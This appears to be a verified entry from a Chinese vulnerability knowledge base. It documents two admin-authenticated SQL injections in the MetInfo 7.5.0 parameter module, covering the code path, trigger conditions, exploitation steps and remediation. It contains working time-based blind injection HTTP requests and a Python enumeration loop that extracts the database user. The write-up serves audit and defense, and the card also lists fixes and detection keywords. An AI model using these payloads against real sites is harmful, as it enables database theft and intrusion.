---
id: web-generic-sqli-metinfo-parameter-admin-two-point
title: MetInfo 7.5.0 后台 parameter 两处 SQL 注入：doDelParas 的 id[] 与 doparasave 的 module 直拼
type: scenario
domain: web
path: web/generic/sqli
technique: metinfo-parameter-admin-id-module-sqli
aliases:
- MetInfo SQL注入
- doDelParas id[] 注入
- doparasave module 注入
- delete_para_value
- add_para_value
- MetInfo 后台时间盲注
tags:
- php
- cms
- metinfo
- sqli
- time-based
- admin
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V854
  verified_at: '2026-11-16T10:09:27+08:00'
  notes: 已对照原文与16图核对：图1 doDelParas→delete_para_value、图2 SQL 实为 WHERE pid={$pid}（worker 误写 id，已修正为 pid 并同步改利用形态/时序描述）、图3 DB::query→mysqli、图4 时间盲注 id[]=164...sleep(1) 实测约2,068ms（原文称约2秒，已改）、图7-10 doparasave→table_para→insert_para_list→add_para_value（module 无引号直拼）与 payload 完全一致；图6 盲注跑出 root@localhost。原文 7.5.0 仅为测试环境版本、未给受影响区间，未设 affected_versions。dedup 与前台 search 注入等非同链；dup-scan 无 MetInfo pair。未执行 PoC。
---

## 一句话结论

MetInfo 后台 parameter 模块有两处独立的 SQL 注入：删除属性的 `doDelParas` 把表单数组 `id[]` 的每个值直接传入 `delete_para_value`，拼接成 `DELETE ... WHERE pid = {$pid}`；参数保存的 `doparasave` 把表单 `module` 一路传进 `table_para → insert_para_list → add_para_value`，在 `AND module = {$option['module']}` 处无引号直拼。两处都只需管理员会话，用时间盲注即可取库名、用户名等数据（原文跑出 `root@localhost`）。

## 原理

- **第一处（doDelParas → delete_para_value）**：控制器 `app/system/user/admin/parameter.class.php` 的 `doDelParas()` 取 `$_M['form']['id']` 数组，`foreach ($data as $value)` 后依次调用 `$this->database->del_by_id($value)` 与 `$this->database->delete_para_value($value)`。`parameter_database.class.php` 的 `delete_para_value($pid)` 中构造 `DELETE FROM {$M['table']['para']} WHERE pid = {$pid}`（批量分支还有 `id NOT IN ($paraids)`）后 `DB::query($query)`；`$pid` 没有做整型转换，`DB::query` 又直接执行 `self::$link->query($sql)`（`$link` 是 `mysqli` 对象），于是 `id[]=164 and if(...,sleep(1),0)` 进入 SQL。
- **第二处（doparasave → table_para → insert_para_list → add_para_value）**：`parameter_admin.class.php` 的 `doparasave()` 调用 `table_para($_M['form'], $module = $_M['form']['module'])`。`table_para` 用 `explode(',', $form['allid'])` 取待处理项，`submit_type == 'save'` 时组装 `$info`，其中 `$info['module'] = $module`；当 `is_number($id)` 为假时走 `insert_para_list($info, $module)`。`insert_para_list` 对 `$field['options']` 做 `json_decode(stripslashes(...), true)`，遍历每个 `$option` 时执行 `$option['module'] = $module`，再调用 `add_para_value($option)`。`add_para_value` 拼接 `SELECT * FROM {$M['table']['para']} WHERE pid = {$option['pid']} AND value = '{$option['value']}' AND module = {$option['module']} AND lang = '{$lang}'`——`module` 两侧没有引号，注入的表达式会作为 SQL 语法直接执行。
- **利用形态**：第一处是数字型上下文（`pid = 164 and if(...)`），第二处是表达式上下文（`module = -1 or if(...)`）；两处都可以用 `sleep()` 做时间盲注，也可以替换成报错/联合技巧取数。
- **为什么成立**：两处都把后台表单值当作 SQL 片段拼接，`DB::query` 没有预处理；参数模块属于后台功能，但管理员会话可能来自弱口令、SQL 注入、CSRF 或其他后台入口，因此仍是一条完整注入链。
- **影响**：以 Web 数据库账号读取任意表（管理员哈希、会员数据、配置），原文用 `user()` 验证拿到 `root@localhost`；若数据库权限高还可进一步读写文件。

## 触发条件

- 已获得 MetInfo 后台管理员会话（`met_auth`、`met_key` Cookie）。
- 目标为 parameter 模块可用的 MetInfo 版本（原文测试 MetInfo 7.5.0）。
- MySQL/MariaDB 支持 `sleep()`、`if()`，且 Web 用户有查询目标表的权限。
- 第一处要求目标表存在默认记录（原文用 `id=164`）；第二处需要按表单结构构造 `allid/submit_type/type-a/options-a/module`。

## 利用步骤

1. 登录后台，抓取 parameter 模块的删除/保存请求，确认 `met_auth`、`met_key` 会话。
2. 第一处：向 `/admin/?n=user&c=parameter&a=doDelParas` POST `id[]=164 and if((select ascii(substr(user(),1,1)))>0,sleep(1),0)`，观察响应耗时是否约 2 秒（原文实测约 2,068ms，del_by_id/delete_para_value 两次调用均可能触发 sleep）。
3. 第二处：向 `/admin/?n=parameter&c=parameter_admin&a=doparasave` POST `allid=a&submit_type=save&type-a=6&options-a={"0":{"0":"0"}}&module=-1 or if((select ascii(mid(user(),1,1)))>1,sleep(0.03),0)`，确认插入分支被走到并出现延时。
4. 用脚本按位枚举 `user()`/`database()`/管理员表哈希：每次改 `substr` 的位号与候选 ASCII，响应耗时超过阈值即命中。
5. 取到数据后按需扩大目标表；注意后台日志与清理。

## PoC

```http
POST /admin/?n=user&c=parameter&a=doDelParas HTTP/1.1
Host: cms.cn
Cookie: met_auth=<admin session>; met_key=<value>
Content-Type: application/x-www-form-urlencoded

id[]=164+and+if((select+substr(version(),1,1))>0,sleep(1),0)
```

```http
POST /admin/?n=parameter&c=parameter_admin&a=doparasave HTTP/1.1
Host: cms.cn
Cookie: met_auth=<admin session>; met_key=<value>
Content-Type: application/x-www-form-urlencoded

allid=a&submit_type=save&type-a=6&options-a={"0":{"0":"0"}}&module=-1 or if((select ascii(mid(user(),1,1)))>1,sleep(0.03),0)
```

```python
# 时间盲注骨架（原文思路）
for pos in range(1, 16):
    for code in range(30, 150):
        payload = "-1 or if((select ascii(mid(user(),%d,1)))=%d,sleep(0.03),1)" % (pos, code)
        # POST 到 doparasave，带上 allid/submit_type/type-a/options-a 与上面构造的 module
        if resp.elapsed.total_seconds() > 0.8:
            print(chr(code), end="")
```

## 变体与关联

- `table_para` 的 `update_para_list` 分支同样接收 `$module`，可作第二条注入路径；`del_para_list` 也是候选 sink，审计时应逐个核对参数是否整型化。
- 同一 CMS 的前台注入：[[web-generic-sqli-metinfo-search-para-base64-blind]]（search 的 para 参数 base64 盲注）；本卡是后台 parameter 模块的两处独立注入。
- 同类「后台多点多处注入」：[[web-generic-sqli-beescms-admin-multi-point-numeric-delete-parent-injection]]、[[web-generic-sqli-dongsheng-logistics-multi-entry-concat]]；本卡第一处为数组元素直拼、第二处为无引号 module 表达式。
- 关联后台其他入口：MetInfo 后台 thumb 配置读取见 [[web-generic-file-inclusion-metinfo-thumb-dir-config-read]]，可作为管理员会话之外的补充信息面。

## 检测与防御

- **修复**：所有进入 SQL 的 id、pid、module 先做强类型转换（`intval`）或白名单；`module` 只允许系统模块枚举值；统一改用 PDO/mysqli 预处理语句，`DB::query` 不接收拼接后的 SQL。
- **权限**：parameter 模块只授予必要管理员，后台加 CSRF 防护与二次认证；降低数据库账号权限，禁止 FILE 与高权限账户。
- **检测**：审计后台 parameter 请求中出现 `sleep(`、`if(`、`substr(`、`mid(`、`user()` 等关键字；监控响应耗时异常与同一会话的批量枚举请求；数据库慢查询日志中 `SLEEP` 调用可作补充信号。
- **响应**：发现注入后轮换管理员会话与数据库口令，排查同会话的其他后台操作（文件删除/上传、配置修改）。
